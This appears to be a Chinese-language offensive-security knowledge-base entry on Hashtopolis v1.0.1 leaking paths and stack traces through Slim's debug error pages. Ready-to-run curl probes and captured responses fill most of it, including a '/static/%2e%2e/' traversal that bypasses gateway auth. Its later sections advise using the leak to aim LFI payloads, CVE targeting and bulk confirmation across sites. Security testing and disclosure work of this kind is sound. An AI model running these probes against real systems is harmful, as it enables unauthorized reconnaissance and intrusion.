# Hashtopolis v1.0.1 — Slim displayErrorDetails 生产开启（未授权绝对路径 / 完整堆栈）

## 0. 一句话结论

Slim 的 `displayErrorDetails` 在生产仍为 `true`：任何落到 Slim 前端控制器的未命中路由 / 未捕获异常，
都会把**完整异常对象**或 **HTML 调试页**原样返回给匿名请求，泄露 docroot 绝对路径、vendor 布局、
v2 入口文件与行号、8 帧调用栈。两条投递通道：直连 `/api/v2/**`，或经 Apache `/static/%2e%2e/`
单层穿越（网关把 `/api/*` 拦成 401 时仍能打到 Slim 错误中间件）。

## 1. 适用面 / 指纹

- 产品：Hashtopolis v1.0.1，API 独立域名（本例 `hapi.<domain>`），路由前缀 `/api/v2/`。
- 栈：PHP + Slim（vendor 路径形如 `vendor/slim/slim/Slim/Middleware/RoutingMiddleware.php`），Apache 前置。
- 实测绝对路径（两站同构建）：
  - docroot = `/var/www/html/src`
  - v2 入口 = `/var/www/html/src/api/v2/index.php`（`App->run()` 在 175 行）
  - vendor = `/var/www/html/vendor`（位于 docroot 上一级）
  - 异常点 = `/var/www/html/vendor/slim/slim/Slim/Middleware/RoutingMiddleware.php:76`
- 缺陷本质：`displayErrorDetails => true`（等价 `$app->addErrorMiddleware(true, true, true)` 或 Settings 里开 debug），
  ErrorMiddleware 把未捕获的 `HttpNotFoundException` 整个对象序列化给客户端。
- 前提：HTTPS 可达，**无需任何 Cookie / Token / 账号**。

## 2. 复现

### 2.1 通道 A：直连 HTML 调试页（1855 字节指纹）

```bash
curl -sk --noproxy '*' -i 'https://<HOST>/api/v2/'
```

实测回显：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html;charset=UTF-8
Content-Length: 1855

<h1>404 Not Found</h1>
<div><p>The application could not run because of the following error:</p>
<h2>Details</h2>
<div><strong>Type:</strong> Slim\Exception\HttpNotFoundException</div>
<div><strong>File:</strong> /var/www/html/vendor/slim/slim/Slim/Middleware/RoutingMiddleware.php</div>
<div><strong>Line:</strong> 76</div>
<h2>Trace</h2>
<pre>#0 .../RoutingMiddleware.php(44)
#1 .../MiddlewareDispatcher.php(129)
#2 .../Slim/Middleware/ErrorMiddleware.php(77)
...
#5 .../Slim/App.php(209)
#6 .../Slim/App.php(193)
#7 /var/www/html/src/api/v2/index.php(175): Slim\App->run()
#8 {main}</pre>
```

body sha1：`e8e0b1b09bd2...`（1855B，可当作同构建指纹）。换任意不存在路由同样成立，
说明是错误中间件行为，不依赖某个特定业务路由。

### 2.2 通道 B：JSON 异常对象（判据最硬）

```bash
curl -sk --noproxy '*' -i \
  -H 'User-Agent: Mozilla/5.0' \
  -H 'Accept: application/json' \
  https://<HOST>/api/v2/auth/jwks.json
```

实测：

```http
HTTP/1.1 404
Content-Type: application/json

{"message":"404 Not Found","exception":[{"type":"Slim\\Exception\\HttpNotFoundException","code":404,"message":"Not found.","file":"/var/www/html/vendor/slim/slim/Slim/Middleware/RoutingMiddleware.php","line":76}]}
```

一次请求同时拿到：绝对路径、框架 vendor 布局、精确行号。

### 2.3 通道 C：`/static/%2e%2e/` 穿越到达同一调试页（网关拦 /api/* 时用）

```bash
# 正控：穿越一层到 Web 根，落到已注册前缀 /api/v2/ 的 Slim 前端控制器
curl -sk --noproxy '*' -i --path-as-is 'https://<HOST>/static/%2e%2e/api/v2/'
# → 404 / Content-Length: 1855 / text/html;charset=UTF-8 / sha1 e8e0b1b09bd2（与 2.1 逐字相同）

# POST 同样触发
curl -sk --noproxy '*' -i --path-as-is -X POST \
  -H 'Content-Type: application/json' --data '{"a":1}' \
  'https://<HOST>/static/%2e%2e/api/v2/'
# → 仍 404 / 1855B 同一调试页

# 对照组：穿越到不存在/非 PHP 的文件 → Apache 原生 404，无路径无堆栈
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  --path-as-is 'https://<HOST>/static/%2e%2e/zzz.php'
# → 404 / 236B

# 应用确实在跑的旁证（canonical 路径 200）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://<HOST>/api/v2/openapi.json'
# → 200 / 902991B
```

要点：
- `/static/%2e%2e/<x>` 由 Cloudflare 原样放行、Apache 解码 `%2e%2e` 后上跳一级到 Web 根，
  详见 KB `apache-static-prefix-single-percent2e2e-traversal-gateway-au`（id 971）。
- 客户端**必须**原样保留 `%2e%2e`：curl `--path-as-is`，或 python `http.client` 直接写原始 path；
  requests/urllib3 会归一化。
- 深度上限 = Web 根一级；相邻双 `../`（`%2e%2e/%2e%2e/`、`%2e%2e%2f`）通常被 CF 统一 400。

### 2.4 通道 D：OIDC 端点回显内部文件路径

```bash
curl -sk --noproxy '*' -i -X POST \
  -H 'Content-Type: application/json' -H 'Content-Length: 0' \
  https://<HOST>/api/v2/auth/oauth-token
```

实测：

```http
HTTP/1.1 400
{"title":"No jwks.json found, upload the jwks public keys to /keys/jwks.json to use OIDC authentication","type":"about:blank","status":400}
```

→ 泄露内部路径 `/keys/jwks.json`，并确认该实例**未启用 OIDC/JWKS**（该认证面无可用凭据入口，属负情报）。

## 3. 判据

命中（任一）：
1. 404 JSON 体出现 `"exception":[{"type":"Slim\\Exception\\...` 且带 `"file"` / `"line"`；
2. HTML 错误页出现 `Type: Slim\Exception\HttpNotFoundException` 与 `Trace` 段，且含 `/var/www/html/...` 绝对路径；
3. `oauth-token` 400 文案里出现 `/keys/jwks.json`。

**证伪**：
- 若上述端点只返回 `{"title":"404 Not Found"}` 之类无 file/line 的简洁体 ⇒ `displayErrorDetails=false`，本条不成立。
- 若 `/static/%2e%2e/api/v2/` 与 `/static/%2e%2e/zzz.php` 返回同大小同内容的 Apache 404 ⇒ 请求没落到 PHP/Slim，
  穿越或前缀映射无效，机制不成立。

## 4. 利用价值与后续落点

- 精确定位 docroot（`/var/www/html/src`）与 vendor 位于其上一级 → 给路径遍历 / LFI / 任意文件读取载荷做精确深度基准。
- 拿到 Slim 及 vendor 目录结构 → 对照 composer 依赖版本打已知 CVE，推断路由/中间件顺序。
- 确认生产开着 debug → 后续任何未捕获异常都可能继续吐源码窗口 / SQL / 配置细节；对 `/api/v2/**`
  各接口做畸形参数试探（注意 `@Valid`/类型错误常先于业务鉴权触发）。
- 穿越通道可复用于「网关只按字面 `/api/` 前缀鉴权」的部署，直接把请求送进 Slim 错误中间件。
- 本次**未**由此直接取得凭据、后台权限或数据库权限，仅为侦察级信息泄露（定级 low）。

## 5. 失败 / 误判的常见原因

- 只打 `/api/v2/` 根路径而该路径恰好被路由或 SPA 回落吃掉 → 用一个随机路由做基线，别用业务路径。
- 客户端先归一化/截断路径 → 必须 `--path-as-is` 或 `http.client` 原始 path。
- 本机 fake-IP / 全局代理劫持 DNS → 必须 `--noproxy '*'`（requests `trust_env=False`），否则打到本地代理的 502。
- 多 vhost 共用 IP 时 Host/SNI 错 → 必须钉 `hapi.<domain>`，否则落到默认站返回别的 404 页。
- 静态敏感文件（`.git/config`、`.env`、`src/config/config.json`）在这类目标上实测均 Apache 404，
  **不要**据此判断「没漏洞」——本缺陷只体现在框架错误中间件。
- 注意 404 与 400 都是预期状态码，**不要用状态码判断命中**，要看响应体里有没有 file/line/Trace。
- 同一构建多站部署时 body 逐字相同（同 sha1），可用作「一台命中即全站命中」的批量确认信号。